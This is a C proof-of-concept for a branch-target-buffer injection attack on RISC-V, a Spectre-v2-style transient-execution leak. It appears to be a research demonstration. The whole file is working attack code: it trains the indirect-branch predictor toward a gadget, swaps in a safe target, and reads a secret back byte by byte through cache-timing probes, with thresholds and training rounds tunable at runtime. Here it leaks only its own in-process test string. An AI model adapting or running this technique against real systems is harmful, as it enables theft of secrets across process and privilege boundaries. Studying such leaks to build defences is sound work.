#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#ifndef SECRET
#define SECRET "RISCV_BTB"
#endif
/* probe[byte * STRIDE] maps each byte value to a distinct cache line. */
#define STRIDE 64
#define PROBE_N 256
#define PROBE_SZ (PROBE_N * STRIDE)
/* Cache-thrashing buffer used to reduce leftover cache state between phases. */
#define EVICT_SZ (256 * 1024)
/* Pointer-chase state to create data-dependent delay before indirect call. */
#define CHASE_N (16 * 1024)
#define DEF_TRIALS 5
#define DEF_TRAIN 32
#define DEF_THR 76

static uint8_t probe[PROBE_SZ], evict_buf[EVICT_SZ];
static uint32_t chase[CHASE_N], chase_head = 1;
/* Volatile sink prevents the compiler from removing memory accesses. */
static volatile uint8_t sink;
typedef void (*fn_t)(uint8_t *, uint8_t *);

static inline uint64_t rdcycle64(void) {
    uint64_t c;
    __asm__ volatile("rdcycle %0" : "=r"(c));
    return c;
}

static inline void fence_rw(void) { __asm__ volatile("fence rw, rw" ::: "memory"); }

static inline uint64_t timed_load(volatile uint8_t *p) {
    /* Time one load; lower latency suggests the line was brought into cache. */
    fence_rw();
    uint64_t t1 = rdcycle64();
    sink ^= *p;
    fence_rw();
    return rdcycle64() - t1;
}

static inline void evict_caches(void) {
    for (size_t i = 0; i < EVICT_SZ; i += 64) sink ^= evict_buf[i];
    fence_rw();
}

__attribute__((noinline))
static void gadget(uint8_t *secret_addr, uint8_t *probe_base) {
    /* Transiently touches one probe line indexed by secret byte value. */
    sink ^= probe_base[(size_t)(*secret_addr) * STRIDE];
}

__attribute__((noinline))
static void safe(uint8_t *a, uint8_t *b) {
    (void)a;
    (void)b;
    sink ^= 1;
}

static inline uint32_t delay_chain(void) {
    /* Adds latency so predictor-driven fetch/dispatch has a wider window. */
    uint32_t x = chase_head;
    for (int i = 0; i < 24; i++) x = chase[x & (CHASE_N - 1)];
    chase_head = x;
    return x;
}

__attribute__((noinline))
static void victim_dispatch(volatile fn_t slot[2], uint8_t *a, uint8_t *b) {
    fn_t f = slot[delay_chain() & 1];
    f(a, b);
}

static uint8_t leak_byte(uint8_t *target, int trials, int train_rounds,
                         uint64_t thr, int *best_score) {
    int hits[256] = {0}, best = 0, any_hit = 0;
    uint64_t lats[256] = {0};
    volatile fn_t slot[2] = {safe, safe};

    for (int t = 0; t < trials; t++) {
        evict_caches();
        /* 1) Train BTB/predictor toward gadget on this indirect dispatch site. */
        slot[0] = gadget;
        slot[1] = gadget;
        for (int i = 0; i < train_rounds; i++) victim_dispatch(slot, target, probe);

        /* 2) Swap to safe target and execute once; stale prediction may hit gadget transiently. */
        slot[0] = safe;
        slot[1] = safe;
        evict_caches();
        victim_dispatch(slot, target, probe);

        /* 3) Probe all candidate cache lines and collect timing evidence. */
        for (int c = 0; c < 256; c++) {
            uint64_t dt = timed_load(&probe[c * STRIDE]);
            lats[c] += dt;
            if (dt < thr) hits[c]++;
        }
    }

    for (int c = 0; c < 256; c++) {
        if (hits[c]) {
            any_hit = 1;
            break;
        }
    }

    /* Choose best candidate by hits first, then tie-break by lower latency. */
    for (int c = 1; c < 256; c++) {
        if (any_hit) {
            if (hits[c] > hits[best] || (hits[c] == hits[best] && lats[c] < lats[best])) best = c;
        } else if (lats[c] < lats[best]) {
            best = c;
        }
    }

    *best_score = any_hit ? hits[best] : (int)(lats[best] / (uint64_t)trials);
    return (uint8_t)best;
}

int main(void) {
    const char *secret = SECRET, *e;
    int n = (int)strlen(secret), trials = DEF_TRIALS, train = DEF_TRAIN;
    uint64_t thr = DEF_THR;

    setvbuf(stdout, NULL, _IONBF, 0);
    /* Optional runtime knobs for quick tuning without recompilation. */
    if ((e = getenv("TRIALS"))) {
        int v = atoi(e);
        if (v > 0 && v <= 1000) trials = v;
    }
    if ((e = getenv("TRAIN"))) {
        int v = atoi(e);
        if (v > 0 && v <= 200) train = v;
    }
    if ((e = getenv("THR"))) {
        uint64_t v = strtoull(e, NULL, 10);
        if (v > 0 && v < 10000) thr = v;
    }

    memset(probe, 1, sizeof(probe));
    memset(evict_buf, 3, sizeof(evict_buf));
    /* Build a deterministic pseudo-random pointer chain for delay_chain(). */
    for (uint32_t i = 0; i < CHASE_N; i++) chase[i] = (i * 167u + 13u) & (CHASE_N - 1);

    printf("=== RISC-V BTB Injection PoC ===\n");
    printf("secret len=%d, trials=%d, train=%d, threshold=%llu\n", n, trials, train,
           (unsigned long long)thr);
    printf("gadget=%p safe=%p\n\n", (void *)gadget, (void *)safe);

    int correct = 0;
    for (int i = 0; i < n; i++) {
        int score = 0;
        uint8_t b = leak_byte((uint8_t *)(secret + i), trials, train, thr, &score);
        uint8_t exp = (uint8_t)secret[i];
        int ok = (b == exp);
        correct += ok;
        printf("[%2d] exp=0x%02x('%c')  leak=0x%02x('%c')  score=%d  %s\n", i, exp,
               (exp >= 32 && exp < 127) ? exp : '?', b, (b >= 32 && b < 127) ? b : '?', score,
               ok ? "[OK]" : "[??]");
    }

    printf("\nRecovered: %d/%d bytes\n", correct, n);
    return 0;
}
